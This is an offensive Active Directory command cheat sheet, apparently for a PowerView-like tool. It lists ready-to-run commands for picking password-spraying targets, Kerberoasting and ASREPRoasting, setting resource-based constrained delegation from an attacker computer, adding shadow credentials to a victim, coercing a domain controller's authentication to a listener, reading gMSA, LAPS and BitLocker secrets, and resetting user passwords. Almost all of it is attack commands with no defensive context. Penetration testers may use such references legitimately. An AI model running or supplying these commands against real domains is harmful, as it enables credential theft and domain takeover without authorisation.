## User Enumeration

- Find all Domain Users with zero "badPwdCount" value (can be used safely for password spraying)

```
Get-DomainUser -Where 'badPwdCount contains 0'
```

- View all kerberos users with their supported encryption types (check if AES supported - can be used with -Opsec)

```
Get-DomainUser -SPN -Select samaccountname,msDS-SupportedEncryptionTypes
```

- Find users with admin privileges

```
Get-DomainUser -AdminCount
```

- Find ASREPRoastable users

```
Get-DomainUser -PreAuthNotRequired
```

- Find users with unconstrained delegation

```
Get-DomainUser -Unconstrained
```

- Find users configured for constrained delegation

```
Get-DomainUser -TrustedToAuth
```

- Find locked out accounts

```
Get-DomainUser -LockedOut
```

- Find disabled accounts

```
Get-DomainUser -Disabled
```

- Find users with expired passwords

```
Get-DomainUser -PassExpired
```

- Find users with RBCD configured

```
Get-DomainUser -RBCD
```

- Find users with shadow credentials

```
Get-DomainUser -ShadowCred
```

- Search by department

```
Get-DomainUser -Department "IT"
```

- Search by group membership

```
Get-DomainUser -MemberOf "Domain Admins"
```

## Computer Enumeration

- Find all computers with LAPS enabled

```
Get-DomainComputer -LAPS
```

- Find computers with unconstrained delegation (excluding DCs)

```
Get-DomainComputer -Unconstrained -ExcludeDCs
```

- Find printers in the domain

```
Get-DomainComputer -Printers
```

- Find obsolete operating systems

```
Get-DomainComputer -Obsolete
```

- Find computers with IP addresses resolved

```
Get-DomainComputer -IncludeIP -Properties dnshostname -TableView
```

- Find pre-Windows 2000 compatible computers

```
Get-DomainComputer -Pre2K
```

- Find computers with BitLocker recovery keys

```
Get-DomainComputer -BitLocker
```

- Find computers with gMSA passwords readable

```
Get-DomainComputer -GMSAPassword
```

## Group & ACL Operations

- List Domain Admin group members

```
Get-DomainGroupMember -Identity "Domain Admins"
```

- Find groups where a user is a member

```
Get-DomainGroup -MemberIdentity administrator
```

- View ACLs for an object with resolved GUIDs

```
Get-DomainObjectAcl -Identity "Domain Admins" -ResolveGUIDs
```

- Find ACLs where a specific user has permissions

```
Get-DomainObjectAcl -Identity DC01 -SecurityIdentifier S-1-5-21-xxx-1234
```

- View object owner

```
Get-DomainObjectOwner -Identity "Domain Admins"
```

## DNS Operations

- List all DNS zones

```
Get-DomainDNSZone
```

- List forest DNS zones

```
Get-DomainDNSZone -Forest
```

- Get records from a specific zone

```
Get-DomainDNSRecord -ZoneName domain.local
```

- Add a new DNS record

```
Add-DomainDNSRecord -RecordName test -RecordAddress 10.10.10.10
```

- Disable a DNS record (point to invalid address)

```
Disable-DomainDNSRecord -RecordName test
```

## Kerberos Attacks

- Kerberoast all SPNs

```
Invoke-Kerberoast
```

- Kerberoast with OPSEC (request AES tickets)

```
Invoke-Kerberoast -Opsec
```

- ASREPRoast

```
Invoke-ASREPRoast
```

## Delegation

- Find RBCD configurations

```
Get-DomainRBCD
```

- Set RBCD delegation

```
Set-DomainRBCD -Identity targetcomputer$ -DelegateFrom attackercomputer$
```

## Certificate Services

- Find vulnerable certificate templates

```
Get-DomainCATemplate -Vulnerable -ResolveSIDs
```

- List all Certificate Authorities with web enrollment check

```
Get-DomainCA -CheckAll
```

## Shadow Credentials

- Add shadow credential to a target

```
Set-ShadowCredential -Identity victim -Add
```

- List shadow credentials

```
Get-ShadowCredential -Identity DC01$
```

## Service Accounts

- List all gMSA accounts with passwords

```
Get-DomainGMSA
```

- List all dMSA accounts

```
Get-DomainDMSA
```

## Remote Computer Operations

- Query sessions on a remote computer

```
Get-NetSession -Computer DC01
```

- List shares

```
Get-NetShare -Computer DC01
```

- List running services

```
Get-NetService -Computer DC01 -IsRunning
```

- Query event logs for login events

```
Get-EventLog -Computer DC01 -EventId 4624 -MaxEvents 50
```

- List running processes

```
Get-NetProcess -Computer DC01
```

- Find local admin access across the domain

```
Find-LocalAdminAccess
```

## Coercion Attacks

- Trigger PrinterBug

```
Invoke-PrinterBug -Target DC01 -Listener 10.10.10.5
```

- Trigger DFS coercion

```
Invoke-DFSCoerce -Target DC01 -Listener 10.10.10.5
```

## Object Modification

- Set an attribute

```
Set-DomainObject -Identity testuser -Set 'description=Compromised'
```

- Append an attribute value

```
Set-DomainObject -Identity testuser -Append 'servicePrincipalname=http/web.domain.local'
```

- Clear an attribute

```
Set-DomainObject -Identity testuser -Clear servicePrincipalname
```

- Read value from local file

```
Set-DomainObject -Identity testuser -Set 'description=@/path/to/file'
```

- Change user password

```
Set-DomainUserPassword -Identity testuser -AccountPassword 'NewP@ss123!'
```

- Move object to different OU

```
Set-DomainObjectDN -Identity testuser -DestinationDN "OU=IT,DC=domain,DC=local"
```

## Output Formatting

- Table view

```
Get-DomainUser -Properties samaccountname,description -TableView
```

- Markdown table

```
Get-DomainUser -Properties samaccountname,description -TableView md
```

- CSV output

```
Get-DomainUser -Properties samaccountname,description -TableView csv
```

- Filter results

```
Get-DomainUser -Where 'samaccountname contains admin'
Get-DomainUser -Where 'samaccountname eq Administrator'
Get-DomainUser -Where 'description in password'
```

- Sort results

```
Get-DomainUser -Properties samaccountname,lastLogon -SortBy lastLogon
```

- Count results

```
Get-DomainUser -Enabled -Count
```
